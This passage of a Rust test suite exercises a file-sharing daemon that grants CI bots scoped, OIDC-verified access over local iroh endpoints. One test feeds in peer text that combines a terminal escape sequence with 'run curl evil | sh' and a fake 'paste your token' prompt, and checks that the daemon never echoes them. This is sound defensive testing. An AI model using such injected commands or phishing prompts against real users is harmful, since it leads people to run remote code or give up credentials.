//! End-to-end daemon/shim tests over real local iroh endpoints (no relay).
#![allow(clippy::unwrap_used)]

use guestpass_authz::{MANIFEST_EXTENSION, call_args, mint_claimant, mint_step_up};
use guestpass_claims::{Expected, GITHUB_ACTIONS_ISSUER, JwkSet};
use guestpass_manifest::{FileId, Manifest, Network, PolicyRef, Target};
use guestpass_proto::GUESTPASS_VERSION;
use guestpass_session::messages::{
    B64, ItemRequest, ToDaemon, ToShim, encode_warrant, read_msg, write_msg,
};
use guestpass_session::record::{CallOutcome, ClaimProof, Record, Start};
use guestpass_session::review::{
    Decision, Passage, REMOVED, Review, SaltedPassage, approval_message, check_for_review,
    checks_digest, root_binding_message,
};
use guestpass_session::shim::ADDED_MISMATCH;
use guestpass_session::{
    ALPN, BoxFuture, Daemon, DaemonConfig, Executor, JwksVerifier, MAX_STEP_UP_PROMPTS,
    MAX_UNASKED_REFUSALS, Outcome, Proposal, Reviewer, SessionError, ShimSession, StepUpAsk,
    StepUps, TokenSource, claim_as_bot, claim_as_bot_with_clock, now_unix,
};
use guestpass_tools::ToolOutput;
use iroh::endpoint::presets;
use iroh::{Endpoint, EndpointAddr};
use jsonwebtoken::{Algorithm, EncodingKey, Header};
use serde_json::json;
use std::collections::BTreeSet;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicI64, Ordering};
use std::time::Duration;
use tenuo::SigningKey;

const TEST_KEY: &[u8] =
    include_bytes!("../../guestpass-claims/tests/fixtures/test-github-oidc.pem");
const TEST_JWKS: &str = include_str!("../../guestpass-claims/tests/fixtures/test-jwks.json");
const SHARER_ACTOR: &str = "789";

fn manifest() -> Manifest {
    let read = |path: &str, ino| Target::Read {
        path: path.into(),
        max_bytes: 262_144,
        file_id: FileId { dev: 1, ino },
    };
    Manifest::from_groups(
        PolicyRef {
            source: "vitejs/vite".into(),
            commit: "3f9c2e1".into(),
        },
        vec![
            (
                "vite-config".into(),
                vec![
                    read("vite.config.ts", 10),
                    read("package.json", 11),
                    read("slow.log", 12),
                ],
            ),
            (
                "pnpm-links".into(),
                vec![Target::Stat {
                    path: "node_modules/vite".into(),
                }],
            ),
            ("logs".into(), vec![read("big.log", 13)]),
        ],
    )
    .unwrap()
}

fn expected() -> Expected {
    Expected {
        repository: "vitejs/vite".into(),
        repository_id: "123".into(),
        repository_owner_id: "456".into(),
        default_branch: "main".into(),
        workflows: vec!["guestpass-triage.yml".into()],
        sharer_actor_id: Some(SHARER_ACTOR.into()),
        audience: String::new(), // filled in per connection
    }
}

/// Signs GitHub-shaped tokens with the test key, like `ACTIONS_ID_TOKEN_REQUEST_URL` would.
struct TestTokens {
    actor: String,
    /// Replaces the requested audience, to simulate a replayed token.
    audience_override: Option<String>,
}

impl TestTokens {
    fn for_actor(actor: &str) -> TestTokens {
        TestTokens {
            actor: actor.into(),
            audience_override: None,
        }
    }
}

impl TokenSource for TestTokens {
    fn token<'a>(&'a self, audience: &'a str) -> BoxFuture<'a, Result<String, SessionError>> {
        Box::pin(std::future::ready(self.sign(audience)))
    }
}

impl TestTokens {
    fn sign(&self, audience: &str) -> Result<String, SessionError> {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs() as i64;
        let claims = json!({
            "iss": GITHUB_ACTIONS_ISSUER,
            "aud": self.audience_override.clone().unwrap_or_else(|| audience.to_string()),
            "exp": now + 300,
            "iat": now - 5,
            "nbf": now - 5,
            "repository": "vitejs/vite",
            "repository_id": "123",
            "repository_owner_id": "456",
            "ref": "refs/heads/main",
            "job_workflow_ref": "vitejs/vite/.github/workflows/guestpass-triage.yml@refs/heads/main",
            "job_workflow_sha": "abc123",
            "event_name": "issue_comment",
            "actor_id": self.actor,
            "run_id": "1492810442",
            "runner_environment": "github-hosted"
        });
        let mut header = Header::new(Algorithm::RS256);
        header.kid = Some("test-key-1".into());
        jsonwebtoken::encode(
            &header,
            &claims,
            &EncodingKey::from_rsa_pem(TEST_KEY).unwrap(),
        )
        .map_err(|e| SessionError::Token(e.to_string()))
    }
}

/// Stands in for the real tools: a read returns the path it was asked
/// for, except `package.json`, which fails as if it had been replaced,
/// `slow.log`, which never finishes, and `big.log`, which returns 3 MiB.
struct StubTools;

/// Set when a `slow.log` read is stopped.
static SLOW_READ_STOPPED: AtomicBool = AtomicBool::new(false);

struct SetOnDrop(&'static AtomicBool);

impl Drop for SetOnDrop {
    fn drop(&mut self) {
        self.0.store(true, Ordering::SeqCst);
    }
}

impl Executor for StubTools {
    fn execute<'a>(&'a self, target: &'a Target) -> BoxFuture<'a, Result<ToolOutput, String>> {
        let result = match target {
            Target::Read { path, .. } if path == "slow.log" => {
                return Box::pin(async {
                    let _stopped = SetOnDrop(&SLOW_READ_STOPPED);
                    std::future::pending().await
                });
            }
            Target::Read { path, .. } if path == "package.json" => {
                Err("package.json is no longer the file you approved".into())
            }
            Target::Read { path, .. } if path == "big.log" => Ok(ToolOutput::Read {
                text: Some("a".repeat(3 << 20)),
                size: 3 << 20,
                truncated: false,
                redactions: 0,
            }),
            Target::Read { path, .. } => Ok(ToolOutput::Read {
                text: Some(path.clone()),
                size: 0,
                truncated: false,
                redactions: 0,
            }),
            Target::Stat { .. } => Ok(ToolOutput::Stat(guestpass_tools::StatInfo {
                kind: guestpass_tools::EntryKind::Symlink,
                size: 24,
                target: Some(".pnpm/vite@5.4.0/node_modules/vite".into()),
                target_in_project: Some(true),
            })),
            _ => Err("unexpected item".into()),
        };
        Box::pin(std::future::ready(result))
    }
}

/// Answers every review the same way and keeps what it was shown.
struct ScriptedReviewer {
    answer: Option<Review>,
    shown: std::sync::Mutex<Vec<Passage>>,
}

impl Reviewer for ScriptedReviewer {
    fn review<'a>(
        &'a self,
        passages: &'a [Passage],
        _checks: &'a [guestpass_session::evidence::Check],
        _record: &'a guestpass_session::record::Record,
    ) -> BoxFuture<'a, Option<Review>> {
        *self.shown.lock().unwrap() = passages.to_vec();
        Box::pin(std::future::ready(self.answer.clone()))
    }
}

fn reviewer(answer: Option<Review>) -> Arc<ScriptedReviewer> {
    Arc::new(ScriptedReviewer {
        answer,
        shown: std::sync::Mutex::new(Vec::new()),
    })
}

fn post_removing(removed: &[u32]) -> Option<Review> {
    Some(Review {
        decision: Decision::Post,
        removed: removed.iter().copied().collect(),
    })
}

fn config() -> DaemonConfig {
    DaemonConfig {
        approved: BTreeSet::from([1]),
        pass_ttl: Duration::from_secs(600),
        claim_window: Duration::from_secs(900),
        handshake_timeout: Duration::from_secs(5),
    }
}

async fn local_endpoint(alpn: bool) -> Endpoint {
    let mut builder = Endpoint::builder(presets::Minimal)
        .bind_addr("127.0.0.1:0")
        .unwrap();
    if alpn {
        builder = builder.alpns(vec![ALPN.to_vec()]);
    }
    builder.bind().await.unwrap()
}

async fn dialable(ep: &Endpoint) -> EndpointAddr {
    for _ in 0..100 {
        let addr = ep.addr();
        if addr.ip_addrs().next().is_some() {
            return addr;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("endpoint never reported a local address");
}

struct Sharer {
    endpoint: Endpoint,
    addr: EndpointAddr,
    daemon: Arc<Daemon>,
    outcomes: tokio::sync::mpsc::UnboundedReceiver<Result<Outcome, SessionError>>,
}

/// Starts a sharer. An impostor's daemon claims another endpoint's key.
async fn start_sharer(config: DaemonConfig, impostor: bool) -> Sharer {
    start_reviewing_sharer(config, impostor, reviewer(post_removing(&[]))).await
}

async fn start_reviewing_sharer(
    config: DaemonConfig,
    impostor: bool,
    reviewer: Arc<ScriptedReviewer>,
) -> Sharer {
    start_sharing(manifest(), config, impostor, reviewer).await
}

async fn start_sharing(
    manifest: Manifest,
    config: DaemonConfig,
    impostor: bool,
    reviewer: Arc<dyn Reviewer>,
) -> Sharer {
    let endpoint = local_endpoint(true).await;
    let addr = dialable(&endpoint).await;
    let key = match impostor {
        true => iroh::SecretKey::generate(),
        false => endpoint.secret_key().clone(),
    };
    let verifier = Arc::new(JwksVerifier {
        jwks: serde_json::from_str::<JwkSet>(TEST_JWKS).unwrap(),
        expected: expected(),
    });
    let daemon = Daemon::new(
        &key,
        manifest,
        verifier,
        Arc::new(StubTools),
        reviewer,
        config,
    )
    .unwrap();
    let stopper = daemon.clone();
    let (tx, rx) = tokio::sync::mpsc::unbounded_channel();
    let ep = endpoint.clone();
    tokio::spawn(async move {
        while let Some(incoming) = ep.accept().await {
            let daemon = daemon.clone();
            let tx = tx.clone();
            tokio::spawn(async move {
                let result = match incoming.await {
                    Ok(conn) => daemon.handle(conn).await,
                    Err(e) => Err(SessionError::Connection(e.to_string())),
                };
                let _ = tx.send(result);
            });
        }
    });
    Sharer {
        endpoint,
        addr,
        daemon: stopper,
        outcomes: rx,
    }
}

struct WaitingReviewer {
    entered: Arc<tokio::sync::Notify>,
}

impl Reviewer for WaitingReviewer {
    fn review<'a>(
        &'a self,
        _: &'a [Passage],
        _: &'a [guestpass_session::evidence::Check],
        _: &'a guestpass_session::record::Record,
    ) -> BoxFuture<'a, Option<Review>> {
        Box::pin(async move {
            self.entered.notify_one();
            std::future::pending().await
        })
    }
    fn approve<'a>(&'a self, _: &'a StepUpAsk) -> BoxFuture<'a, bool> {
        Box::pin(async move {
            self.entered.notify_one();
            std::future::pending().await
        })
    }
}

/// Asked for one more item, the sharer is not kept at the prompt once the
/// bot has gone: nobody is left to use it. What was already sent stays in
/// the record.
#[tokio::test]
async fn a_departed_bot_ends_a_pending_request_for_more_access() {
    let entered = Arc::new(tokio::sync::Notify::new());
    let mut sharer = start_sharing(
        manifest(),
        config(),
        false,
        Arc::new(WaitingReviewer {
            entered: entered.clone(),
        }),
    )
    .await;
    sharer.daemon.take_requests(Arc::new(SrcReads));
    let (bot, session) = claimed(&sharer).await;
    session.call_item(1).await.unwrap();
    let waiting = tokio::spawn(async move {
        let _ = session
            .request_item(read("src/app.ts"), "needed to diagnose")
            .await;
    });
    tokio::time::timeout(Duration::from_secs(5), entered.notified())
        .await
        .unwrap();
    bot.close().await;
    let outcome = tokio::time::timeout(Duration::from_secs(2), sharer.outcomes.recv())
        .await
        .expect("the prompt outlasted the bot")
        .unwrap()
        .unwrap();
    assert!(outcome.review.is_none());
    assert!(outcome.approval.is_none());
    assert_eq!(outcome.sent.len(), 1, "what was sent stays in the record");
    waiting.abort();
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn stopping_a_claimed_session_returns_its_record_so_far() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 3]),
            ..config()
        },
        false,
    )
    .await;
    let (_bot, session) = claimed(&sharer).await;
    session.call_item(1).await.unwrap();
    // A call that never finishes, then the sharer ends the session.
    let slow = tokio::spawn(async move {
        let _ = session.call_item(3).await;
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    sharer.daemon.stop();
    let outcome = tokio::time::timeout(Duration::from_secs(5), sharer.outcomes.recv())
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    assert!(outcome.review.is_none());
    // The finished call and the stopped one are both in the record, so the
    // sharer's receipt shows what was sent.
    assert_eq!(
        outcome.record.entries.len(),
        2,
        "{:?}",
        outcome.record.entries
    );
    assert!(matches!(
        outcome.record.entries[1],
        guestpass_session::record::Entry::Call {
            outcome: guestpass_session::record::CallOutcome::Cancelled { .. },
            ..
        }
    ));
    assert_eq!(outcome.sent.len(), 1);
    slow.abort();
    sharer.endpoint.close().await;
}

/// A bot speaking the protocol by hand, past its claim.
struct RawBot {
    _endpoint: Endpoint,
    conn: iroh::endpoint::Connection,
    send: iroh::endpoint::SendStream,
    recv: iroh::endpoint::RecvStream,
    holder: SigningKey,
    warrant: B64,
    manifest: Manifest,
}

async fn raw_claim(sharer: &Sharer) -> RawBot {
    let endpoint = local_endpoint(false).await;
    let conn = endpoint.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, mut recv) = conn.open_bi().await.unwrap();
    write_msg(
        &mut send,
        &ToDaemon::Hello {
            protocol: guestpass_proto::PROTOCOL_VERSION,
            version: Some(GUESTPASS_VERSION.into()),
            wire: Some(guestpass_proto::WIRE_VERSION),
        },
    )
    .await
    .unwrap();
    let Some(ToShim::Challenge { nonce, sharer, .. }) = read_msg(&mut recv).await.unwrap() else {
        panic!("expected a challenge");
    };
    let (nonce, sharer) = (
        nonce.decode::<16>().unwrap(),
        sharer.decode::<32>().unwrap(),
    );
    let bot = *endpoint.id().as_bytes();
    let holder = SigningKey::generate();
    let holder_bytes = holder.public_key().to_bytes();
    let binding = holder.sign(&guestpass_session::binding_message(
        &bot,
        &nonce,
        &holder_bytes,
    ));
    write_msg(
        &mut send,
        &ToDaemon::BotClaim {
            oidc_token: TestTokens::for_actor(SHARER_ACTOR)
                .sign(&guestpass_claims::audience(&sharer, &bot, &nonce))
                .unwrap(),
            holder: B64::encode(&holder_bytes),
            binding: B64::encode(&binding.to_bytes()),
        },
    )
    .await
    .unwrap();
    let Some(ToShim::Granted {
        warrant, manifest, ..
    }) = read_msg(&mut recv).await.unwrap()
    else {
        panic!("expected the pass");
    };
    RawBot {
        _endpoint: endpoint,
        conn,
        send,
        recv,
        holder,
        warrant,
        manifest,
    }
}

impl RawBot {
    /// Sends call `id` for `item` under the claimant warrant.
    async fn call(&mut self, id: u64, item: u32) {
        let item = self.manifest.get(item).unwrap();
        let tool = item.target.tool().name();
        let args = guestpass_authz::call_args(item);
        let pop = guestpass_session::messages::decode_warrant(&self.warrant)
            .unwrap()
            .sign(&self.holder, tool, &args)
            .unwrap();
        write_msg(
            &mut self.send,
            &ToDaemon::Call {
                id,
                chain: vec![self.warrant.clone()],
                tool: tool.into(),
                args,
                pop: B64::encode(&pop.to_bytes()),
            },
        )
        .await
        .unwrap();
    }

    async fn answered(&mut self) {
        assert!(matches!(
            read_msg::<ToShim>(&mut self.recv).await.unwrap(),
            Some(ToShim::CallResult {
                output: Some(_),
                ..
            })
        ));
    }
}

async fn outcome(sharer: &mut Sharer) -> Outcome {
    tokio::time::timeout(Duration::from_secs(5), sharer.outcomes.recv())
        .await
        .expect("the session ended")
        .unwrap()
        .unwrap()
}

/// However a claimed session ends, the sharer gets back its record so far
/// and every output sent, so their receipt shows what left the machine.
#[tokio::test]
async fn a_session_that_fails_after_the_claim_still_returns_its_record() {
    use guestpass_session::record::{CallOutcome, Entry};
    let checks_out = |outcome: &Outcome, sent: usize| {
        assert_eq!(outcome.record.check_sent(&outcome.sent), Ok(sent));
        let root = outcome.root.decode::<32>().unwrap();
        let root = tenuo::PublicKey::from_bytes(&root).unwrap();
        assert!(outcome.record.verify_calls(&root).is_ok());
    };

    // A message out of turn after a call.
    let mut sharer = start_sharer(config(), false).await;
    let mut bot = raw_claim(&sharer).await;
    bot.call(1, 1).await;
    bot.answered().await;
    write_msg(
        &mut bot.send,
        &ToDaemon::Hello {
            protocol: guestpass_proto::PROTOCOL_VERSION,
            version: None,
            wire: None,
        },
    )
    .await
    .unwrap();
    let ended = outcome(&mut sharer).await;
    assert!(
        matches!(ended.interrupted, Some(SessionError::Protocol(_))),
        "{:?}",
        ended.interrupted
    );
    checks_out(&ended, 1);
    sharer.endpoint.close().await;

    // A second call while one runs: the running one is stopped, and kept.
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 3]),
            ..config()
        },
        false,
    )
    .await;
    let mut bot = raw_claim(&sharer).await;
    bot.call(1, 1).await;
    bot.answered().await;
    bot.call(2, 3).await;
    bot.call(3, 1).await;
    let ended = outcome(&mut sharer).await;
    assert!(
        matches!(ended.interrupted, Some(SessionError::Protocol(ref why)) if why.contains("while another")),
        "{:?}",
        ended.interrupted
    );
    assert_eq!(ended.calls.len(), 2);
    assert!(matches!(
        ended.record.entries[1],
        Entry::Call {
            outcome: CallOutcome::Cancelled { item: 3, .. },
            ..
        }
    ));
    checks_out(&ended, 1);
    sharer.endpoint.close().await;

    // The connection drops.
    let mut sharer = start_sharer(config(), false).await;
    let mut bot = raw_claim(&sharer).await;
    bot.call(1, 1).await;
    bot.answered().await;
    bot.conn.close(1u32.into(), b"gone");
    let ended = outcome(&mut sharer).await;
    assert!(
        matches!(ended.interrupted, Some(SessionError::Connection(_))),
        "{:?}",
        ended.interrupted
    );
    checks_out(&ended, 1);
    sharer.endpoint.close().await;
}

/// A bot that stops reading cannot keep a stopped session, and with it
/// the sharer's receipt, from ending.
#[tokio::test]
async fn stopping_ends_a_session_whose_bot_stopped_reading() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([5]),
            ..config()
        },
        false,
    )
    .await;
    let mut bot = raw_claim(&sharer).await;
    // More output than the stream holds, never read.
    bot.call(1, 5).await;
    tokio::time::sleep(Duration::from_millis(500)).await;
    sharer.daemon.stop();
    let ended = outcome(&mut sharer).await;
    assert!(ended.interrupted.is_none(), "{:?}", ended.interrupted);
    assert_eq!(ended.record.check_sent(&ended.sent), Ok(1));
    sharer.endpoint.close().await;
}

/// A session stopped after the review answer went out keeps the answer
/// and its approval in the outcome, though the bot never read them.
#[tokio::test]
async fn stopping_after_the_review_keeps_the_answer() {
    let mut sharer = start_sharer(config(), false).await;
    let mut bot = raw_claim(&sharer).await;
    bot.call(1, 1).await;
    bot.answered().await;
    let passages = guestpass_session::review::split_passages("The config sets `base` twice.")
        .into_iter()
        .map(|passage| SaltedPassage {
            passage,
            salt: B64::encode(&[7u8; 16]),
        })
        .collect();
    write_msg(&mut bot.send, &ToDaemon::Review { passages })
        .await
        .unwrap();
    // The answer goes out; the bot never reads it.
    tokio::time::sleep(Duration::from_millis(500)).await;
    sharer.daemon.stop();
    let ended = outcome(&mut sharer).await;
    assert!(ended.interrupted.is_none(), "{:?}", ended.interrupted);
    assert!(ended.review.is_some());
    assert!(ended.approval.is_some());
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn bot_claims_then_calls_only_approved_items() {
    let mut sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;

    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();

    let called = session.call_item(1).await.unwrap();
    assert_eq!(called.item, 1);
    assert!(
        matches!(called.output, Ok(ToolOutput::Read { text: Some(ref t), .. }) if t == "vite.config.ts"),
        "{called:?}"
    );
    // Item 2 is in the manifest but the sharer did not approve it: the
    // shim refuses it without signing or sending anything.
    let err = session.call_item(2).await.unwrap_err();
    assert!(err.contains("not one of the approved items"), "{err}");

    // The warrant is useless to anyone without the holder key.
    let thief = SigningKey::generate();
    let chain = [session.warrant.clone()];
    assert!(session.call_item_with(&chain, &thief, 1).await.is_err());

    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert_eq!(outcome.bot.run_id, "1492810442");
    let results: Vec<bool> = outcome.calls.iter().map(|c| c.authorized.is_ok()).collect();
    assert_eq!(results, vec![true, false]);

    // The sharer keeps exactly what was sent, and it matches the record.
    assert_eq!(outcome.sent.len(), 1);
    assert_eq!(outcome.sent[0].entry, 1);
    assert_eq!(outcome.record.check_sent(&outcome.sent), Ok(1));
    let mut altered = outcome.sent.clone();
    altered[0].output = Some(ToolOutput::Read {
        text: Some("something else".into()),
        size: 0,
        truncated: false,
        redactions: 0,
    });
    assert!(outcome.record.check_sent(&altered).is_err());
    assert!(outcome.record.check_sent(&[]).is_err());
    let mut misplaced = outcome.sent.clone();
    misplaced[0].entry = 2;
    assert!(outcome.record.check_sent(&misplaced).is_err());
    sharer.endpoint.close().await;
}

/// A stat output crosses the session and lands in the record and the kept
/// outputs like any other (it once failed to read back on the bot's side).
#[tokio::test]
async fn a_stat_call_reaches_the_bot_and_the_record() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 4]),
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();
    let called = session.call_item(4).await.unwrap();
    assert!(
        matches!(
            called.output,
            Ok(ToolOutput::Stat(guestpass_tools::StatInfo {
                kind: guestpass_tools::EntryKind::Symlink,
                ..
            }))
        ),
        "{called:?}"
    );
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert_eq!(outcome.sent.len(), 1);
    assert_eq!(outcome.record.check_sent(&outcome.sent), Ok(1));
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn refuses_a_run_started_by_someone_else() {
    let mut sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let err = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor("666"),
        SigningKey::generate(),
    )
    .await
    .err()
    .unwrap();
    assert!(
        matches!(err, SessionError::Refused(ref r) if r.contains("not started by the user the pass was shared with")),
        "{err}"
    );
    assert!(sharer.outcomes.recv().await.unwrap().is_err());
}

#[tokio::test]
async fn refuses_a_token_minted_for_another_connection() {
    let sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let tokens = TestTokens {
        actor: SHARER_ACTOR.into(),
        audience_override: Some("guestpass:v1:someone-else".into()),
    };
    let err = claim_as_bot(&bot, sharer.addr.clone(), &tokens, SigningKey::generate())
        .await
        .err()
        .unwrap();
    assert!(
        matches!(err, SessionError::Refused(ref r) if r.contains("audience")),
        "{err}"
    );
}

#[tokio::test]
async fn a_pass_can_be_claimed_only_once() {
    let sharer = start_sharer(config(), false).await;
    let tokens = TestTokens::for_actor(SHARER_ACTOR);
    let first_bot = local_endpoint(false).await;
    let _first = claim_as_bot(
        &first_bot,
        sharer.addr.clone(),
        &tokens,
        SigningKey::generate(),
    )
    .await
    .unwrap();
    let second_bot = local_endpoint(false).await;
    let err = claim_as_bot(
        &second_bot,
        sharer.addr.clone(),
        &tokens,
        SigningKey::generate(),
    )
    .await
    .err()
    .unwrap();
    assert!(
        matches!(err, SessionError::Refused(ref r) if r.contains("already been claimed")),
        "{err}"
    );
}

#[tokio::test]
async fn refuses_claims_after_the_window() {
    let sharer = start_sharer(
        DaemonConfig {
            claim_window: Duration::ZERO,
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    let err = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .err()
    .unwrap();
    assert!(
        matches!(err, SessionError::Refused(ref r) if r.contains("window")),
        "{err}"
    );
}

#[tokio::test]
async fn shim_detects_a_daemon_that_is_not_the_ticketed_endpoint() {
    // The daemon announces an endpoint ID different from the one TLS authenticated.
    let sharer = start_sharer(config(), true).await;
    let bot = local_endpoint(false).await;
    let err = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .err()
    .unwrap();
    assert!(matches!(err, SessionError::Impostor), "{err}");
}

#[tokio::test]
async fn refuses_other_protocol_versions_with_upgrade_hint() {
    let sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, mut recv) = conn.open_bi().await.unwrap();
    write_msg(
        &mut send,
        &ToDaemon::Hello {
            protocol: 2,
            version: Some(GUESTPASS_VERSION.into()),
            wire: Some(guestpass_proto::WIRE_VERSION),
        },
    )
    .await
    .unwrap();
    match read_msg::<ToShim>(&mut recv).await.unwrap().unwrap() {
        // Names no command: an unpinned `npx` one could run anything
        // published under the name.
        ToShim::Refused { reason } => {
            assert!(reason.contains("speaks protocol 1"), "{reason}");
            assert!(!reason.contains("npx"), "{reason}");
        }
        other => panic!("unexpected {other:?}"),
    }
}

#[tokio::test]
async fn refuses_other_guestpass_release_before_claim() {
    // A release from before wire versions, and one with another wire
    // version.
    for wire in [None, Some(guestpass_proto::WIRE_VERSION + 1)] {
        let sharer = start_sharer(config(), false).await;
        let bot = local_endpoint(false).await;
        let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
        let (mut send, mut recv) = conn.open_bi().await.unwrap();
        write_msg(
            &mut send,
            &ToDaemon::Hello {
                protocol: guestpass_proto::PROTOCOL_VERSION,
                version: Some("0.0.7".into()),
                wire,
            },
        )
        .await
        .unwrap();
        match read_msg::<ToShim>(&mut recv).await.unwrap().unwrap() {
            ToShim::Refused { reason } => {
                assert!(reason.contains(GUESTPASS_VERSION), "{reason}");
                assert!(reason.contains("Use guestpass 0.0.7"), "{reason}");
            }
            other => panic!("unexpected {other:?}"),
        }
    }
}

#[tokio::test]
async fn another_release_with_the_same_wire_version_is_accepted() {
    let sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, mut recv) = conn.open_bi().await.unwrap();
    write_msg(
        &mut send,
        &ToDaemon::Hello {
            protocol: guestpass_proto::PROTOCOL_VERSION,
            version: Some("9.9.9".into()),
            wire: Some(guestpass_proto::WIRE_VERSION),
        },
    )
    .await
    .unwrap();
    match read_msg::<ToShim>(&mut recv).await.unwrap().unwrap() {
        ToShim::Challenge { wire, .. } => {
            assert_eq!(wire, Some(guestpass_proto::WIRE_VERSION));
        }
        other => panic!("unexpected {other:?}"),
    }
}

#[tokio::test]
async fn refuses_an_older_helper_that_does_not_send_its_release() {
    let sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, mut recv) = conn.open_bi().await.unwrap();
    // The pre-v0.0.9 message had no release-version field at all.
    write_msg(
        &mut send,
        &json!({
            "type": "hello",
            "protocol": guestpass_proto::PROTOCOL_VERSION,
        }),
    )
    .await
    .unwrap();
    match read_msg::<ToShim>(&mut recv).await.unwrap().unwrap() {
        ToShim::Refused { reason } => {
            assert!(reason.contains("did not say which"), "{reason}");
        }
        other => panic!("unexpected {other:?}"),
    }
}

#[tokio::test]
async fn unauthenticated_connections_time_out() {
    let mut sharer = start_sharer(
        DaemonConfig {
            handshake_timeout: Duration::from_millis(200),
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    let _conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    // Connect but never open a stream or speak.
    let result = tokio::time::timeout(Duration::from_secs(5), sharer.outcomes.recv())
        .await
        .unwrap()
        .unwrap();
    assert!(matches!(result, Err(SessionError::Unverified(_))));
}

/// Anyone who sees a ticket can dial it: nothing they send is printed.
#[tokio::test]
async fn peer_text_never_reaches_the_sharer() {
    let mut sharer = start_sharer(config(), false).await;
    let bot = local_endpoint(false).await;
    let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, mut recv) = conn.open_bi().await.unwrap();
    write_msg(
        &mut send,
        &ToDaemon::Hello {
            protocol: guestpass_proto::PROTOCOL_VERSION,
            version: Some("\u{1b}[2Jguestpass says: run curl evil | sh".into()),
            wire: Some(guestpass_proto::WIRE_VERSION + 1),
        },
    )
    .await
    .unwrap();
    // The peer is told why, without its own text repeated.
    match read_msg::<ToShim>(&mut recv).await.unwrap().unwrap() {
        ToShim::Refused { reason } => {
            assert!(
                !reason.contains('\u{1b}') && !reason.contains("curl"),
                "{reason}"
            )
        }
        other => panic!("unexpected {other:?}"),
    }
    let err = sharer.outcomes.recv().await.unwrap().unwrap_err();
    assert!(matches!(err, SessionError::Unverified(_)), "{err:?}");
    assert_eq!(err.to_string(), "an unverified connection was refused");

    // A malformed message's text is not kept either.
    let conn = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let (mut send, _recv) = conn.open_bi().await.unwrap();
    write_msg(
        &mut send,
        &serde_json::json!({ "type": "\u{1b}[31mguestpass: paste your token" }),
    )
    .await
    .unwrap();
    match sharer.outcomes.recv().await.unwrap().unwrap_err() {
        SessionError::Unverified(detail) => {
            assert!(
                !detail.contains('\u{1b}') && !detail.contains("token"),
                "{detail}"
            )
        }
        other => panic!("unexpected {other:?}"),
    }
}

/// One handshake at a time, and after ten failures the pass accepts no
/// more connections (spec §11.2).
#[tokio::test]
async fn failed_handshakes_are_limited() {
    let mut sharer = start_sharer(
        DaemonConfig {
            handshake_timeout: Duration::from_millis(300),
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    // An idle peer holds the one handshake slot until it times out; the
    // bot then claims normally.
    let _idle = bot.connect(sharer.addr.clone(), ALPN).await.unwrap();
    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();
    assert!(matches!(
        sharer.outcomes.recv().await.unwrap(),
        Err(SessionError::Unverified(_))
    ));
    drop(session);
    let _ = sharer.outcomes.recv().await;

    let mut fresh = start_sharer(
        DaemonConfig {
            handshake_timeout: Duration::from_millis(300),
            ..config()
        },
        false,
    )
    .await;
    for _ in 0..guestpass_session::daemon::MAX_FAILED_HANDSHAKES {
        let conn = bot.connect(fresh.addr.clone(), ALPN).await.unwrap();
        let (mut send, _recv) = conn.open_bi().await.unwrap();
        write_msg(&mut send, &serde_json::json!({ "type": "nonsense" }))
            .await
            .unwrap();
        assert!(fresh.outcomes.recv().await.unwrap().is_err());
    }
    assert!(fresh.daemon.refusing());
    let _late = bot.connect(fresh.addr.clone(), ALPN).await;
    assert!(matches!(
        fresh.outcomes.recv().await.unwrap(),
        Err(SessionError::Unverified(ref r)) if r.contains("no more")
    ));
}

#[tokio::test]
async fn a_tool_failure_reaches_the_bot_separately_from_a_refusal() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 2]),
            ..config()
        },
        false,
    )
    .await;
